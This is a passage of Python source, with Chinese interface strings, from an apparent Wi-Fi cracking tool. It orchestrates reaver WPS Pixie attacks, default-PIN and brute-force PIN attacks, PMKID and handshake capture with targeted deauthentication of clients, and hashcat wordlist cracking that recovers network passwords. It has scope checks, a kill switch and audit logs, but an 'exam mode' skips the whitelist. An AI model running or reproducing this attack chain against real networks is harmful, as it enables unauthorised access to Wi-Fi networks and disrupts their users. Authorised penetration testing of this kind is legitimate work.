                            "wps_pin_only", tid=tid)
        if parsed.get("locked_hint"):
            return _outcome("失败", "WPS 已锁定", "wps_locked", tid=tid)
        if parsed.get("rate_limited"):
            return _outcome("失败", "WPS 限速", "wps_rate_limited",
                            tid=tid)
        if parsed.get("assoc_fail"):
            return _outcome("失败", "WPS 关联失败（AP 未回应）",
                            "assoc_fail", tid=tid)
        if res.get("timed_out"):
            return _outcome("失败", f"{label}超时", "timeout", tid=tid)
        return _outcome("失败", f"{label}未破解：看日志原文",
                        "failed", tid=tid)

    def _run_wps_default_pins(self, tid, ap, runner, q, cancel=None):
        for pin in DEFAULT_WPS_PINS:
            if cancel is not None and cancel.is_set():
                return _outcome("失败", "默认 PIN 被取消", "cancelled",
                                tid=tid)
            q.put(("log", "自动链：试默认 PIN…"))
            res = runner.run(
                wps_pin_command(ap["bssid"], str(ap["channel"]), pin,
                                iface=self._monitor_iface),
                timeout_s=120, parser=parse_reaver_line)
            out = self._wps_outcome(tid, q, res["parsed"], res, "默认 PIN")
            if out["kind"] in ("cracked", "wps_locked",
                               "wps_rate_limited", "cancelled"):  # attack-persist-v1
                return out
        return _outcome("失败", "默认 PIN 全部未中", "failed", tid=tid)

    def _run_wps_brute(self, tid, ap, runner, q, cancel=None):
        q.put(("log", "自动链：WPS PIN 暴力开始（最长 2 小时，"
                      "一键停止可中断；AP 锁定则无解）。"))
        res = runner.run(
            wps_brute_command(ap["bssid"], str(ap["channel"]),
                              iface=self._monitor_iface),
            timeout_s=7200, parser=parse_reaver_line)
        return self._wps_outcome(tid, q, res["parsed"], res, "PIN 暴力")

    def _run_auto(self, tid, ap, runner, q, cancel=None,
                  backend="aireplay-ng"):
        """platform-complete-v1 + attack-persist-v1: PMKID/Pixie/握手 multi-round retry
        with radio+channel recheck between rounds; WPS locked or
        rate-limited skips remaining WPS steps; every round ends
        with one clean conclusion line (also kept for the evidence
        pack); cancel / Kill Switch stops immediately."""
        cancel = cancel or threading.Event()
        conclusions = self._step_conclusions.setdefault(tid, []) \
            if hasattr(self, "_step_conclusions") else []
        warn = signal_warning(ap.get("power"))
        if warn:
            q.put(("log", f"自动链：{ap.get('ssid', '')} {warn}"))
            conclusions.append(f"结论：信号检查 → {warn}")
        steps = []
        ok_pmkid, _ = pmkid_tools_present()
        if ok_pmkid:
            steps.append(("PMKID", lambda: self._run_pmkid(
                tid, ap, runner, q, cancel=cancel)))
        else:
            q.put(("log", "自动链：PMKID 工具缺失，跳过这一步。"))
            conclusions.append("结论：PMKID → 跳过（工具缺失）")
        steps += [
            ("Pixie", lambda: self._run_wps(tid, ap, runner, q,
                                            cancel=cancel)),
            ("默认PIN", lambda: self._run_wps_default_pins(
                tid, ap, runner, q, cancel=cancel)),
            ("握手", lambda: self._run_handshake(
                tid, ap, runner, q, window_s=HANDSHAKE_WINDOW_S,
                cancel=cancel, backend=backend)),
            ("PIN暴力", lambda: self._run_wps_brute(
                tid, ap, runner, q, cancel=cancel)),
        ]
        wps_steps = {"Pixie", "默认PIN", "PIN暴力"}
        wps_locked = False
        last = _outcome("失败", "自动链全部方法未破解", "failed", tid=tid)
        for name, fn in steps:
            if cancel.is_set() or self.killswitch.is_locked():
                q.put(("log", "自动链中止：已取消或 Kill Switch 锁定。"))
                conclusions.append("结论：自动链 → 取消")
                return _outcome("失败", "自动链被取消", "cancelled",
                                tid=tid)
            if wps_locked and name in wps_steps:
                q.put(("log", f"自动链：WPS 已锁定/限速，跳过 {name}，"
                              "不耗时间。"))
                conclusions.append(f"结论：{name} → 跳过（WPS 锁定/限速）")
                continue
            limit = RETRY_LIMITS.get(name, 1)
            for attempt in range(1, limit + 1):
                if cancel.is_set() or self.killswitch.is_locked():
                    q.put(("log", "自动链中止：已取消或 Kill Switch 锁定。"))
                    conclusions.append("结论：自动链 → 取消")
                    return _outcome("失败", "自动链被取消", "cancelled",
                                    tid=tid)
                if name != "PMKID" and not self._ensure_radio_worker(
                        q, ap.get("channel", 6)):
                    last = _outcome("失败", f"{name} 前射频未就绪",
                                    "radio_fail", tid=tid)
                    line = step_conclusion(name, last, attempt, limit)
                    q.put(("log", line)); conclusions.append(line)
                    break
                q.put(("log", f"自动链：开始 {name}"
                              f"（第 {attempt}/{limit} 轮）…"))
                try:
                    out = fn()
                except Exception as exc:
                    q.put(("log", f"自动链：{name} 异常 {exc!r}。"))
                    out = _outcome("失败", f"{name} 异常：{exc}",
                                   "exception", tid=tid)
                if not isinstance(out, dict):
                    out = last
                last = out
                line = step_conclusion(name, out, attempt, limit)
                q.put(("log", line)); conclusions.append(line)
                if out["kind"] in ("wps_locked", "wps_rate_limited"):
                    wps_locked = True
                if out["kind"] in ("cracked", "cancelled"):
                    return out
                again, why = retry_decision(name, attempt, out["kind"])
                if not again:
                    if limit > 1:
                        q.put(("log", f"自动链：{name} 不再重试（{why}）。"))
                    break
                q.put(("log", f"自动链：{name} {why}，轮间复查信道/网卡…"))
                if not self._recheck_radio(q, ap, cancel):
                    q.put(("log", f"自动链：{name} 轮间射频复查失败，"
                                  "停止重试，继续下一步。"))
                    break
        return _outcome(
            "失败",
            f"自动链全部方法未破解（最后一步：{last['note']}）",
            "failed", tid=tid)

    def _recheck_radio(self, q, ap, cancel) -> bool:
        """attack-persist-v1: between retry rounds verify monitor
        ready + target channel; rebuild via _ensure_radio_worker
        when the monitor interface is gone."""
        if cancel is not None and cancel.is_set():
            return False
        if self.killswitch.is_locked():
            return False
        try:
            ch = int(ap.get("channel") or 6)
        except (TypeError, ValueError):
            ch = 6
        ok, why = nic.channel_recheck(
            ch, self._monitor_iface, self._attack_iface)
        q.put(("log", f"轮间复查：信道 {ch} "
                      f"{'PASS' if ok else 'FAIL'}（{why}）"))
        if ok:
            return True
        if not self._ensure_radio_worker(q, ch):
            return False
        ok, why = nic.channel_recheck(
            ch, self._monitor_iface, self._attack_iface)
        q.put(("log", f"轮间复查（重建后）：信道 {ch} "
                      f"{'PASS' if ok else 'FAIL'}（{why}）"))
        return ok

    def _hand_card_back_to_nm(self) -> None:
        """platform-complete-v1: alias of restore_card."""
        self.restore_card(reason="任务结束")

    def _write_evidence_pack(self, task, state, note) -> None:
        """platform-polish-v1: per-task evidence file, no PIN/PSK."""
        try:
            out_dir = os.path.join(self._base_dir, "reports")
            os.makedirs(out_dir, exist_ok=True)
            stamp = time.strftime("%Y%m%d-%H%M%S")
            path = os.path.join(
                out_dir, f"task-{task['id']}-{stamp}.md")
            lines = [
                f"# 任务 #{task['id']} 证据包", "",
                f"- 目标：{task.get('ssid', '')} {task.get('bssid', '')}",
                f"- 信道：{task.get('channel', '')}",
                f"- 方法：{task.get('method', '')}",
                f"- 结果：{state}（{redact_line(note)}）",
                f"- 握手文件：{task.get('handshake_file', '') or '无'}",
                f"- 时间：{stamp}", "",
                "## 每步结论（attack-persist-v1）", "",
                *([redact_line(l) for l in
                   getattr(self, "_step_conclusions", {}).get(
                       task["id"], [])] or ["（无自动链结论行）"]),
                "", "## 日志尾部", "",
                *[redact_line(l) for l in self._log_lines[-80:]],
            ]
            with open(path, "w", encoding="utf-8") as fh:
                fh.write("\n".join(lines) + "\n")
            self.log(f"证据包已写：{path}")
        except OSError as exc:
            self.log(f"证据包写入失败：{exc!r}")

    def _defense_checks(self) -> list:
        """platform-polish-v1: read-only local defense checks."""
        checks = []
        try:
            ssh = subprocess.run(["systemctl", "is-active", "ssh"],
                                 capture_output=True, text=True,
                                 timeout=5)
        except (OSError, subprocess.TimeoutExpired):
            ssh = type("R", (), {"stdout": "未知"})()
        checks.append(("SSH 服务", ssh.stdout.strip() or "未知",
                       "不用就保持关闭；要用先改密钥登录"))
        try:
            ss = subprocess.run(["ss", "-tlnp"], capture_output=True,
                                text=True, timeout=5)
        except (OSError, subprocess.TimeoutExpired):
            ss = type("R", (), {"stdout": ""})()
        listening = [l for l in ss.stdout.splitlines()[1:]
                     if "0.0.0.0" in l or "[::]" in l]
        checks.append(("对外监听端口", f"{len(listening)} 个",
                       "逐个确认是不是自己开的服务"))
        fw = shutil.which("ufw")
        checks.append(("防火墙 ufw", "已装" if fw else "未装",
                       "未装时安全靠没有服务对外监听"))
        checks.append(("Kill Switch",
                       "已锁定" if self.killswitch.is_locked() else "未锁定",
                       "一键停止后自动锁定"))
        checks.append(("审计日志", "正常" if self.audit else "失败",
                       "审计写不进时主动动作停用"))
        return checks

    def _refresh_defense(self) -> None:
        """platform-complete-v1: defense checks on a worker."""
        self._defense_lbl.config(text="自检中…")
        def _work():
            rows = [f"{n}：{v}（{note}）"
                    for n, v, note in self._defense_checks()]
            self._ui_queue.put(("defense_result", "\n".join(rows)))
            self._ui_queue.put(("log", "防御自检完成。"))
        threading.Thread(target=_work, daemon=True).start()
        if not self._audit_event("执行", action="防御自检",
                                  result="已启动"):
            self.log("防御自检审计写入失败。")

    def _radio_busy_refuse(self, action: str) -> bool:
        """platform-complete-v1: radio mutex for scan/rebuild/NIC/
        manual deauth while a radio task runs."""
        if self.parallel.active_count() > 0:
            self.log(f"{action}被拒：射频任务正在运行，先一键停止或等它结束。")
            self._alert("射频占用", "已有射频任务在运行，先一键停止或等它结束。")
            return True
        return False

    def _start_attack(self, method: str) -> None:
        """platform-complete-v1: gate -> scope -> freshness ->
        confirm -> prepare -> create+transition(verified) ->
        audit -> reserve slot on main thread -> worker."""
        allowed, gate_reason = self._gate_active_action("attack")
        if not allowed:
            self.log(f"主动动作被拒：{gate_reason}")
            self._alert("主动动作被拒", gate_reason)
            if not self._audit_event("拒绝", action=f"开始攻击 {method}",
                                     result=f"拒绝：{gate_reason}"):
                self.log("拒绝审计写入失败。")
            return
        if self.parallel.active_count() > 0:
            self._alert("射频占用", "已有射频任务在运行（单射频互斥），"
                        "先一键停止或等它结束。")
            return
        ap = self._selected_ap()
        if not ap:
            self._alert("未选目标", "请先在 AP 列表里点选一个目标。")
            return
        ap = dict(ap)
        if self._exam_mode():
            reason = "考试模式：白名单检查跳过"
            self.log("考试模式：白名单检查跳过（目标现场发现，边界为锁定快照 + Kill Switch）。")
        else:
            ok, reason = self.scope.check(ssid=ap["ssid"],
                                          bssid=ap["bssid"])
            if not ok:
                self.log(f"越界拒绝：{reason}，未启动任何子进程。")
                self._alert("越界拒绝", reason)
                return
        if not self.demo:
            latest = next((a for a in self.aps
                           if a["bssid"] == ap["bssid"]), None)
            if latest is not None and \
                    str(latest["channel"]) != str(ap["channel"]):
                self.log(f"信道已更新：{ap['ssid']} 旧信道 {ap['channel']} "
                         f"→ 最新扫描信道 {latest['channel']}，按新信道跑。")
                ap["channel"] = latest["channel"]
            if latest is not None:
                ap["power"] = latest.get("power", ap.get("power", ""))
            updated = getattr(self, "_aps_updated_at", None)
            age = None if updated is None else time.monotonic() - updated
            if age is None or age > 120:
                age_text = "未知" if age is None else f"{int(age)} 秒前"
                self.log(f"攻击未启动：AP 数据已过期（{age_text}），不盲跑。")
                self._alert("AP 数据已过期",
                            f"扫描数据是{age_text}的，先实时扫描确认信道。")
                if not self._audit_event(
                        "拒绝", action=f"开始攻击 {method}",
                        target=f"{ap['ssid']} {ap['bssid']}",
                        result=f"拒绝：AP 数据过期（{age_text}）"):
                    self.log("拒绝审计写入失败。")
                return
            # attack-persist-v1: weak signal warned + logged
            # before anything runs, never silent hard-running.
            warn = signal_warning(ap.get("power"))
            if warn:
                self.log(f"{ap['ssid']} {warn}")
        if method == "pmkid":
            ok2, reason2 = pmkid_tools_present()
            if not ok2:
                if not self._confirm(
                        "PMKID 不可用",
                        f"{reason2}\n\nPMKID 工具缺失，改走握手 + hashcat？"):
                    self.log("PMKID 不可用，用户未改走握手链。")
                    return
                method = "handshake"
        method_name = {"wps": "WPS", "wps-pin": "WPS -p（已知 PIN）",
                       "handshake": "握手+hashcat", "pmkid": "PMKID",
                       "auto": "自动链 PMKID→Pixie→默认PIN→握手→PIN暴力"}[method]
        pin = ""
        if method == "wps-pin":
            pin = self._ask_text("WPS -p：已知 PIN",
                                 "输入已知的 8 位 WPS PIN（只显示圆点）：",
                                 show="*")
            if pin is None:
                return
            try:
                validate_wps_pin(pin)
            except ValueError as exc:
                self._alert("PIN 格式不对", str(exc))
                return
        backend = self._deauth_backend_var.get()  # main-thread snapshot
        if not self._confirm(
                "人工确认",
                f"确认攻击约定目标？\nSSID：{ap['ssid']}\n"
                f"BSSID：{ap['bssid']}\n信道：{ap['channel']}\n"
                f"方法：{method_name}\n\n范围已校验：{reason}"):
            self.log("人工确认取消，未启动。")
            return
        if not self._prepare_radio_for_attack(method_name):
            return
        tid = self.store.create_task(ap["ssid"], ap["bssid"],
                                     str(ap["channel"]), method_name)
        if not self._transition_checked(tid, "攻击中"):
            self._alert("任务状态异常",
                        f"任务 #{tid} 无法进入攻击中，未启动线程。")
            self.restore_card(reason="任务状态异常")
            return
        if not self._audit_event(
                "批准", action=f"人工确认攻击 #{tid} {method_name}",
                target=f"{ap['ssid']} {ap['bssid']}",
                detail_ref=f"信道 {ap['channel']}，范围已校验：{reason}",
                result="已批准，开始执行"):
            self._transition_checked(tid, "失败", note="审计写入失败")
            self._done_reported.add(tid)
            self.restore_card(reason="审计失败")
            self._audit_fail_closed("攻击批准审计写入")
            return
        cancel = threading.Event()
        q = self._ui_queue
        runner = ChainRunner(
            log_cb=lambda line: _put_log_bounded(q, line),
            progress_cb=lambda parsed, t=tid: q.put(
                ("progress", (t, parsed))),
            cancel=cancel)
        if not self.parallel.register(tid, runner, cancel=cancel):
            self._transition_checked(tid, "失败", note="射频占用")
            self._done_reported.add(tid)
            self.restore_card(reason="射频占用")
            self._alert("射频占用", "已有射频任务在运行。")
            return
        self._cancel_events[tid] = cancel
        self._refresh_tasks()
        threading.Thread(
            target=self._attack_thread,
            args=(tid, ap, method, runner, cancel),
            kwargs={"pin": pin, "backend": backend},
            daemon=True, name=f"attack-{tid}").start()
        self.log(f"任务 #{tid} 已入队：{ap['ssid']} {method_name}")

    def _attack_thread(self, tid, ap, method, runner, cancel,
                       pin: str = "", backend: str = "aireplay-ng"):
        """platform-complete-v1 worker: switch -> release NM ->
        injection gate -> chain -> one task_done; finally
        unregister + restore. Never touches Tk or the store."""
        q = self._ui_queue
        outcome = None
        try:
            if self.demo:
                for pct in (10, 30, 50, 70):
                    if cancel.wait(0.3):
                        break
                    q.put(("progress", (tid, {"progress": float(pct)})))
                outcome = _outcome("失败", "演示模式，未执行真实攻击",
                                   "failed", tid=tid)
                return
            try:
                ch = int(ap["channel"])
            except (TypeError, ValueError):
                ch = 0
            if not ch:
                outcome = _outcome("失败", "信道无效", "failed", tid=tid)
                return
            ok, why = nic.switch_channel(ch, self._monitor_iface,
                                         self._attack_iface)
            q.put(("log", f"换信道 {self._monitor_iface} → {ch}："
                          f"{'PASS' if ok else 'FAIL'}（{why}）"))
            if cancel.is_set():
                outcome = _outcome("失败", "任务被取消", "cancelled",
                                   tid=tid)
                return
            if not ok:
                outcome = _outcome("失败", f"换信道失败：{why}",
                                   "failed", tid=tid)
                return
            if not self._release_card_from_nm(q=q, cancel=cancel):
                outcome = _outcome("失败", "交出 NetworkManager 管理失败",
                                   "failed", tid=tid)
                return
            if not self._injection_gate(tid, q, ap, cancel):
                outcome = _outcome(
                    "失败",
                    "注入不通或被取消，未跑攻击链（见注入测试日志）",
                    "cancelled" if cancel.is_set() else "failed",
                    tid=tid)
                return
            if method == "auto":
                outcome = self._run_auto(tid, ap, runner, q,
                                         cancel=cancel,
                                         backend=backend)
            elif method == "wps":
                outcome = self._run_wps(tid, ap, runner, q,
                                        cancel=cancel)
            elif method == "wps-pin":
                outcome = self._run_wps_pin(tid, ap, runner, q, pin,
                                            cancel=cancel)
            elif method == "pmkid":
                outcome = self._run_pmkid(tid, ap, runner, q,
                                          cancel=cancel)
            else:
                outcome = self._run_handshake(
                    tid, ap, runner, q, cancel=cancel, backend=backend)
        except Exception as exc:
            q.put(("log", f"任务 #{tid} 异常：{exc!r}"))
            outcome = _outcome("失败", f"任务异常：{exc}",
                               "exception", tid=tid)
        finally:
            if outcome is None:
                outcome = _outcome("失败", "任务被取消", "cancelled",
                                   tid=tid)
            q.put(("task_done", outcome))
            self.parallel.unregister(tid)
            self._cancel_events.pop(tid, None)
            self.restore_card(reason="任务结束")

    def _run_wps_pin(self, tid, ap, runner, q, pin, cancel=None):
        res = runner.run(
            wps_pin_command(ap["bssid"], str(ap["channel"]), pin,
                            iface=self._monitor_iface),
            timeout_s=900, parser=parse_reaver_line)
        return self._wps_outcome(tid, q, res["parsed"], res, "WPS -p")

    def _run_wps(self, tid, ap, runner, q, cancel=None):
        """attack-persist-v1: association failure first rechecks
        channel / rebuilds the monitor interface, then retries
        once; locked / rate-limited returns at once so the auto
        chain skips the remaining WPS steps."""
        cancel = cancel or threading.Event()
        out = None
        for attempt in (1, 2):
            res = runner.run(
                wps_command(ap["bssid"], str(ap["channel"]),
                            iface=self._monitor_iface),
                timeout_s=900, parser=parse_reaver_line)
            out = self._wps_outcome(tid, q, res["parsed"], res, "WPS")
            if out["kind"] != "assoc_fail" or attempt == 2:
                return out
            if cancel.is_set() or self.killswitch.is_locked():
                return out
            q.put(("log", "WPS 关联失败：先复查信道/监听口，"
                          "恢复后重试一次，不直接放弃。"))
            if not self._recheck_radio(q, ap, cancel):
                q.put(("log", "WPS 关联失败且射频复查未恢复，"
                              "本轮到此为止。"))
                return out
        return out

    def _run_hashcat(self, tid, hc22000, runner, q, label,
                     cancel=None):
        """platform-complete-v1 + attack-persist-v1: existing wordlists in order —
        room-pattern/small first, giant lists last; exhausted on
        one list moves to the next, cracked/cancelled/timeout
        stops. No mask brute force added. Exhausted (rc=1)
        checked before generic rc failure; --show registered +
        discarded log."""
        candidates = wordlist_candidates()
        if not candidates:
            return _outcome(
                "失败",
                "词表缺失：房间规律/sage.policy/大词表都不存在",
                "hash_exhausted", tid=tid)
        q.put(("log", "hashcat 词表顺序：" + " → ".join(
            c["label"] for c in candidates)))
        tried = []
        for idx, cand in enumerate(candidates):
            if cancel is not None and cancel.is_set():
                return _outcome("失败", f"{label} 被取消",
                                "cancelled", tid=tid)
            tried.append(cand["label"])
            q.put(("log", f"hashcat 跑词表：{cand['label']}"
                          f"（{cand['path']}）"))
            res = runner.run(
                hashcat_command(hc22000, wordlist=cand["path"],
                                session=f"vizcrack-{tid}-{idx}"),
                timeout_s=1800, parser=parse_hashcat_line)
            parsed = res["parsed"]
            recovered = parsed.get("recovered") or (0, 0)
            cracked = (bool(parsed.get("psk")) or recovered[0] > 0
                       or parsed.get("status") == "Cracked")
            if cracked:
                psk = parsed.get("psk")
                if not psk:
                    show = ChainRunner(log_cb=lambda line: None,
                                       cancel=cancel)
                    self.parallel.attach(tid, show)
                    try:
                        show_res = show.run(
                            hashcat_show_command(hc22000),
                            timeout_s=60, parser=parse_hashcat_line)
                        psk = show_res["parsed"].get("psk")
                    except Exception as exc:
                        q.put(("log",
                               f"hashcat --show 未取回 PSK：{exc!r}"))
                    finally:
                        self.parallel.detach(tid, show)
                if psk:
                    q.put(("psk", (tid, psk)))
                q.put(("task_field", (tid, {"progress": 100.0})))
                return _outcome(
                    "已破解",
                    f"{label} 已破解（{cand['label']}）："
                    "PSK 仅任务详情可见",
                    "cracked", tid=tid)
            if res.get("stopped"):
                return _outcome("失败", f"{label} 被取消",
                                "cancelled", tid=tid)
            if parsed.get("exhausted"):
                q.put(("log", f"hashcat：{cand['label']} 穷举未中，"
                              "换下一份词表。"))
                continue
            if res.get("timed_out"):
                return _outcome("失败", f"{label} 超时", "timeout",
                                tid=tid)
            rc = res.get("rc")
            if rc not in (None, 0):
                return _outcome(
                    "失败",
                    f"{label} 失败（rc={rc}，{cand['label']}）："
                    "看日志原文",
                    "failed", tid=tid)
            return _outcome("失败", f"{label} 未破解：看日志原文",
                            "failed", tid=tid)
        return _outcome(
            "失败",
            "密码不在已跑词表（" + "、".join(tried) +
            "）：不要重跑 rockyou",
            "hash_exhausted", tid=tid)

    def _task_tmp_dir(self, tid, kind):
        """platform-complete-v1: unique tmp dir per run."""
        return tempfile.mkdtemp(prefix=f"vizcrack-{kind}-{tid}-")

    def _copy_evidence(self, tid, path, q):
        """platform-complete-v1: copy hash evidence into reports."""
        try:
            dest_dir = os.path.join(self._base_dir, "reports",
                                    f"task-{tid}")
            os.makedirs(dest_dir, exist_ok=True)
            dest = os.path.join(dest_dir, os.path.basename(path))
            shutil.copy2(path, dest)
            q.put(("log", f"证据文件已复制：{dest}"))
            return dest
        except OSError as exc:
            q.put(("log", f"证据复制失败：{exc!r}，仍用 {path}"))
            return path

    def _capture_clients(self, prefix, bssid):
        """attack-persist-v1: clients of the target AP from the
        live capture CSV plus the last scan snapshot."""
        stations = list(getattr(self, "stations", []) or [])
        csv_path = prefix + "-01.csv"
        try:
            with open(csv_path, encoding="utf-8",
                      errors="replace") as fh:
                _, cap_stations = parse_airodump_csv(fh.read())
            stations += cap_stations
        except OSError:
            pass
        seen, out = set(), []
        for st in clients_for_bssid(stations, bssid):
            mac = str(st.get("mac", "")).upper()
            if mac and mac not in seen:
                seen.add(mac)
                out.append(st)
        return out

    def _run_handshake(self, tid, ap, runner, q, window_s=180,
                       cancel=None, backend="aireplay-ng"):
        """attack-persist-v1: longer window (auto chain passes
        HANDSHAKE_WINDOW_S=300); deauth only when the target AP
        actually has associated clients, rechecked every
        CLIENT_CHECK_INTERVAL_S from scan + capture CSV; with no
        client it waits and says so instead of blind deauth."""
        cancel = cancel or threading.Event()
        work = self._task_tmp_dir(tid, "hs")
        prefix = os.path.join(work, "capture")
        try:
            backend, note = resolve_deauth_backend(backend)
        except ValueError as exc:
            return _outcome("失败", f"deauth 被拒：{exc}", "failed",
                            tid=tid)
        q.put(("log", f"deauth 后端：{backend}（{note}）"))

        def _deauth_during_capture():
            side = ChainRunner(
                log_cb=lambda line: _put_log_bounded(q, line),
                cancel=cancel)
            self.parallel.attach(tid, side)
            try:
                elapsed = 0
                last_deauth = -DEAUTH_MIN_INTERVAL_S
                last_wait_log = -60
                while elapsed < window_s:
                    step = min(CLIENT_CHECK_INTERVAL_S,
                               window_s - elapsed)
                    if cancel.wait(step):
                        return
                    elapsed += step
                    clients = self._capture_clients(
                        prefix, ap["bssid"])
                    if not clients:
                        if elapsed - last_wait_log >= 60:
                            last_wait_log = elapsed
                            q.put(("log",
                                   "握手等待：目标 AP 暂无已连客户端，"
                                   "不发 deauth，继续等客户端上线"
                                   f"（已等 {elapsed}/{window_s} 秒）。"))
                        continue
                    if elapsed - last_deauth < DEAUTH_MIN_INTERVAL_S:
                        continue
                    last_deauth = elapsed
                    macs = [str(c.get("mac", "")) for c in clients]
                    q.put(("log",
                           f"握手：目标 AP 有 {len(macs)} 个已连客户端，"
                           "发送定向 deauth 逼重连…"))
                    for cmd in deauth_commands(
                            backend, ap["bssid"],
                            str(ap["channel"]),
                            stations=macs,
                            iface=self._monitor_iface):
                        if cancel.is_set():
                            return
                        side.run(cmd, timeout_s=30)
            except Exception as exc:
                q.put(("log", f"deauth 线程异常：{exc!r}"))
            finally:
                self.parallel.detach(tid, side)

        side_thread = threading.Thread(
            target=_deauth_during_capture, daemon=True,
            name=f"deauth-{tid}")
        side_thread.start()
        q.put(("log", f"握手抓包开始：{ap['ssid']} {ap['bssid']} "
                      f"信道 {ap['channel']}，窗口 {window_s} 秒。"))
        saved_log_cb = runner.log_cb
        runner.log_cb = lambda line: None
        try:
            cap_res = runner.run(
                handshake_capture_command(
                    str(ap["channel"]), prefix,
                    iface=self._monitor_iface, bssid=ap["bssid"]),
                timeout_s=window_s)
        finally:
            runner.log_cb = saved_log_cb
            side_thread.join(timeout=50)  # attack-persist-v1
        if cap_res.get("stopped") or cancel.is_set():
            return _outcome("失败", "握手抓包被取消", "cancelled",
                            tid=tid)
        cap = newest_cap(prefix)
        hc22000 = prefix + ".hc22000"
        if not _remove_stale_file(hc22000):
            q.put(("log", f"警告：旧文件删不掉 {hc22000}，结果可能受污染。"))
        if not cap:
            clients = self._capture_clients(prefix, ap["bssid"])
            note = ("未抓到握手：窗口内目标 AP 无已连客户端，"
                    "等客户端上线再跑" if not clients else
                    "未抓到握手：有客户端但未重连，下一轮再试")
            return _outcome("失败", note, "failed", tid=tid)
        q.put(("task_field", (tid, {"handshake_file": cap})))
        if not shutil.which("hcxpcapngtool"):
            return _outcome("失败", "未装 hcxpcapngtool", "failed",
                            tid=tid)
        conv = runner.run(hcxpcapngtool_convert_command(cap, hc22000),
                          timeout_s=60)
        if conv.get("stopped"):
            return _outcome("失败", "转换被取消", "cancelled", tid=tid)
        if conv.get("timed_out"):
            return _outcome("失败", "转换超时", "timeout", tid=tid)
        if conv.get("rc") not in (None, 0):
            return _outcome("失败", f"转换失败（rc={conv['rc']}）",
                            "failed", tid=tid)
        if not os.path.exists(hc22000):
            return _outcome("失败", "转换失败：.cap 里无有效握手",
                            "failed", tid=tid)
        check = validate_handshake_file(hc22000, bssid=ap["bssid"])
        q.put(("log", f"握手校验：{check['reason']}（{check['tool']}）"))
        if check["checked"] and not check.get("has_handshake"):
            return _outcome("失败", f"握手校验失败：{check['reason']}",
                            "failed", tid=tid)
        saved = self._copy_evidence(tid, hc22000, q)
        q.put(("task_field", (tid, {"handshake_file": saved})))
        return self._run_hashcat(tid, hc22000, runner, q, "hashcat",
                                 cancel=cancel)

    def _restore_after_pmkid(self, q, ap, cancel) -> bool:
        """platform-complete-v1: physical card monitor->managed,
        rebuild virtual monitor, bounce, switch, release NM."""
        ok = True
        for res in nic.run_commands(
                nic.restore_physical_commands(self._attack_iface),
                timeout=15):
            if res.get("rc") != 0:
                ok = False
            q.put(("log", f"PMKID 后恢复物理卡：{' '.join(res['cmd'])} "
                          f"→ rc={res.get('rc')}"))
        if cancel is not None and cancel.is_set():
            return False
        if not self._ensure_radio_worker(q, ap.get("channel", 6)):
            return False
        if not self._release_card_from_nm(q=q, cancel=cancel):
            return False
        return ok

    def _run_pmkid(self, tid, ap, runner, q, cancel=None):
        cancel = cancel or threading.Event()
        ok, reason = pmkid_tools_present()
        if not ok:
            return _outcome("失败", f"PMKID 工具缺失：{reason}",
                            "failed", tid=tid)
        work = self._task_tmp_dir(tid, "pmkid")
        prefix = os.path.join(work, "pmkid")
        pcapng = prefix + ".pcapng"
        hc22000 = prefix + ".hc22000"
        filter_file = os.path.join(work, "filter.txt")
        with open(filter_file, "w", encoding="utf-8") as fh:
            fh.write(ap["bssid"].upper() + "\n")
        attack_iface = getattr(self, "_attack_iface", "wlan1")
        cap_res = None
        try:
            cap_res = runner.run(
                pmkid_capture_command(str(ap["channel"]), prefix,
                                      iface=attack_iface,
                                      filter_file=filter_file),
                timeout_s=120)
        finally:
            # platform-complete-v1: always restore the physical
            # card, even on cancel/exception.
            restored = self._restore_after_pmkid(q, ap, cancel)
            if not restored:
                q.put(("log", "警告：PMKID 后射频恢复未完全成功，"
                              "下一步会复查。"))
        if cap_res.get("stopped") or cancel.is_set():
            return _outcome("失败", "PMKID 被取消", "cancelled",
                            tid=tid)
        # timed_out is the normal end of capture; other rc is not.
        if not cap_res.get("timed_out") and \
                cap_res.get("rc") not in (None, 0, -15):
            return _outcome(
                "失败",
                f"PMKID 抓包失败（rc={cap_res.get('rc')}）：看日志原文",
                "failed", tid=tid)
        if not os.path.exists(pcapng) or os.path.getsize(pcapng) == 0:
            q.put(("log", f"PMKID 结果：未抓到包（{pcapng}）"))
            return _outcome("失败", "PMKID 未抓到包：确认目标在线",
                            "failed", tid=tid)
        q.put(("log", f"PMKID 结果：抓到包（{pcapng}，"
                      f"{os.path.getsize(pcapng)} 字节），转 .hc22000"))
        if not _remove_stale_file(hc22000):
            q.put(("log", f"警告：旧文件删不掉 {hc22000}。"))
        conv = runner.run(pmkid_convert_command(pcapng, hc22000),
                          timeout_s=60)
        if conv.get("stopped"):
            return _outcome("失败", "PMKID 转换被取消", "cancelled",
                            tid=tid)
        if conv.get("timed_out"):
            return _outcome("失败", "PMKID 转换超时", "timeout",
                            tid=tid)
        if conv.get("rc") not in (None, 0):
            return _outcome("失败",
                            f"PMKID 转换失败（rc={conv['rc']}）",
                            "failed", tid=tid)
        if not os.path.exists(hc22000):
            return _outcome("失败", "PMKID 转换失败：无有效 PMKID",
                            "failed", tid=tid)
        check = validate_handshake_file(hc22000, bssid=ap["bssid"])
        q.put(("log", f"PMKID 校验：{check['reason']}"))
        if check["checked"] and not check.get("has_handshake"):
            return _outcome("失败", f"PMKID 校验失败：{check['reason']}",
                            "failed", tid=tid)
        saved = self._copy_evidence(tid, hc22000, q)
        q.put(("task_field", (tid, {"handshake_file": saved})))
        return self._run_hashcat(tid, hc22000, runner, q,
                                 "PMKID hashcat", cancel=cancel)

    def _selected_stations(self) -> list[dict]:
        """设备树里选中的全部设备（树允许多选）。单选时只有一个。"""
        out: list[dict] = []
        for iid in self.dev_tree.selection():
            vals = self.dev_tree.item(iid, "values")
            if not vals:
                continue
            for st in self.stations:
                if st["mac"] == vals[0]:
                    out.append(st)
                    break
            else:
                out.append({"mac": vals[0], "bssid": vals[4]})
        return out

    def _deauth_targets(self, stations) -> None:
        """platform-complete-v1: manual deauth on a registered
        worker, radio mutex, channel switch first, rc reported."""
        allowed, gate_reason = self._gate_active_action("deauth")
        if not allowed:
            self.log(f"主动动作被拒：{gate_reason}")
            self._alert("主动动作被拒", gate_reason)
            return
        if self._radio_busy_refuse("手动 deauth"):
            return
        ap = self._selected_ap()
        ap = dict(ap) if ap else None
        if stations:
            bssid = stations[0].get("bssid") or (ap["bssid"] if ap else "")
        else:
            bssid = ap["bssid"] if ap else ""
        if not bssid:
            self._alert("未选目标", "请先在 AP 列表里点选一个目标。")
            return
        if not self._exam_mode():
            ok, reason = self.scope.check(bssid=bssid)
            if not ok:
                self.log(f"越界拒绝：{reason}，未执行 deauth。")
